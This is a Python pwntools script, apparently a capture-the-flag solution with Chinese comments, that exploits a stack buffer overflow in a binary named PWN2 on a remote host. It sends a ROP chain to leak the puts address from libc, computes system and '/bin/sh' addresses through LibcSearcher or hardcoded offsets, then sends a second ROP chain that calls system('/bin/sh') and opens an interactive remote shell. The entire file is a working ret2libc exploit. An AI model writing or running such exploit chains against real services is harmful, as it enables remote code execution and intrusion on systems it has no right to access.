#!/usr/bin/env python3
"""
PWN2 ROP Exploit - ret2libc
远程利用脚本
"""

from pwn import *
from LibcSearcher import *

context(os='linux', arch='amd64', log_level='info')

# ========== 远程连接配置 ==========
p = remote('1.14.71.254', 28427)
elf = ELF('./PWN2')

# ========== ROP Gadgets ==========
POP_RDI = 0x400c83
RET = 0x4006b9

# ========== PLT/GOT ==========
PUTS_PLT = elf.plt['puts']
PUTS_GOT = elf.got['puts']
ENCRYPT = elf.sym['encrypt']

# ========== Helper ==========
def sl(s):
    p.sendlineafter(b'choice!\n', s)

def sa(a, b):
    p.sendafter(a.encode(), b)

def get_addr():
    return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))

# ========== Phase 1: Leak libc ==========
log.info("Leaking puts@libc...")

# payload: \x00 + 'A'*0x57 + POP_RDI + puts_got + puts_plt + encrypt
payload = b'\x00'
payload += b'a' * 0x57
payload += p64(POP_RDI)
payload += p64(PUTS_GOT)
payload += p64(PUTS_PLT)
payload += p64(ENCRYPT)  # 返回encrypt循环

sl(b'1')
sa('encrypted', payload)

puts_leak = get_addr()
log.success(f"puts@libc = 0x{puts_leak:x}")

# ========== Phase 2: Calc system & binsh ==========
log.info("Calculating libc base...")

libc = LibcSearcher('puts', puts_leak)
try:
    libc.database = 'https://libc.rip'
    libc.select_libc()
    libc_base = puts_leak - libc.dump('puts')
    system = libc_base + libc.dump('system')
    binsh = libc_base + libc.dump('str_bin_sh')
    log.success(f"Libc: {libc.libc_id}")
except:
    # 硬编码偏移
    libc_base = puts_leak - 0x0809c0
    system = libc_base + 0x04f440
    binsh = libc_base + 0x1b3e9a

log.success(f"system = 0x{system:x}")
log.success(f"/bin/sh = 0x{binsh:x}")

# ========== Phase 3: Get shell ==========
log.info("Triggering system('/bin/sh')...")

payload2 = b'\x00'
payload2 += b'a' * 0x57
payload2 += p64(RET)           # 栈对齐
payload2 += p64(POP_RDI)
payload2 += p64(binsh)
payload2 += p64(system)

sl(b'1')
sa('encrypted', payload2)

# ========== Interactive ==========
log.success("Shell acquired!")
p.interactive()
